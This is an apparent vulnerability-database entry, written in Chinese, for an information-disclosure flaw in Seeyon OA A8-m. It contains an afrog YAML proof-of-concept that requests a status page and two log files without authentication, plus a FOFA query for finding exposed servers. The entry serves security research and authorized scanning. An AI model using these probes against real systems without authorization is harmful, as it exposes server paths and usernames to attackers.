---
title: 'seeyon-a8-info-disclosure: 致远OA A8 信息泄露漏洞'
cve: ''
severity: 中危
type: ''
vendor: 致远
product: seeyon a8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-a8-info-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/tPQt9CGlH8iDexJTd1dgswifYKJXzkGD2avpZyn-ZfP82DUGVu6QNvlaOmrmVssECDWNLBYZfACLRI5CdjO9WqSiBvRmFQ3xpP7oSs2ZMx3dG-4O
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A8-status.jsp-%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677094.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20%E7%8A%B6%E6%80%81%E7%9B%91%E6%8E%A7%E9%A1%B5%E9%9D%A2%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A8%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/
- https://zhuanlan.zhihu.com/p/620614198
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Seeyon_OA_A8_m_Information_leakage.json
---

# seeyon-a8-info-disclosure: 致远OA A8 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tPQt9CGlH8iDexJTd1dgswifYKJXzkGD2avpZyn-ZfP82DUGVu6QNvlaOmrmVssECDWNLBYZfACLRI5CdjO9WqSiBvRmFQ3xpP7oSs2ZMx3dG-4O) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：seeyon a8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致远OA A8-m 存在状态监控页面信息泄露，攻击者可以从其中获取网站路径和用户名等敏感信息进一步攻击title="A8-m"fofa：app="致远互联-OA"

## PoC

```yaml
id: seeyon-a8-info-disclosure

info:
  name: 致远OA A8 信息泄露漏洞
  author: zan8in
  severity: medium
  description: |
    致远OA A8-m 存在状态监控页面信息泄露，攻击者可以从其中获取网站路径和用户名等敏感信息进一步攻击
    title="A8-m"
    fofa：app="致远互联-OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20status.jsp%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html
  
rules:
  r0:
    request:
      method: GET
      path: /seeyon/management/status.jsp
    expression: response.status == 200 && response.body.bcontains(b'Server') && response.body.bcontains(b'JVM')  && response.body.bcontains(b'GC')  && response.body.bcontains(b'http-80')
  r1:
    request:
      method: GET
      path: /seeyon/logs/login.log
    expression: response.status == 200 && response.body.bcontains(b'[Access URL]') && response.body.bcontains(b'==>')
  r2:
    request:
      method: GET
      path: /seeyon/logs/v3x.log
    expression: response.status == 200 && response.body.bcontains(b'[QuartzScheduler_Worker-1]  INFO AccountDaoBean:29')
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_seeyon-a8-info-disclosure-致远oa-a8-信息泄露漏洞.yaml`](../../pocs/2025/2025_seeyon-a8-info-disclosure-致远oa-a8-信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-a8-info-disclosure.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A8-status.jsp-%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677094.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20%E7%8A%B6%E6%80%81%E7%9B%91%E6%8E%A7%E9%A1%B5%E9%9D%A2%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A8%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/
- https://zhuanlan.zhihu.com/p/620614198
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Seeyon_OA_A8_m_Information_leakage.json
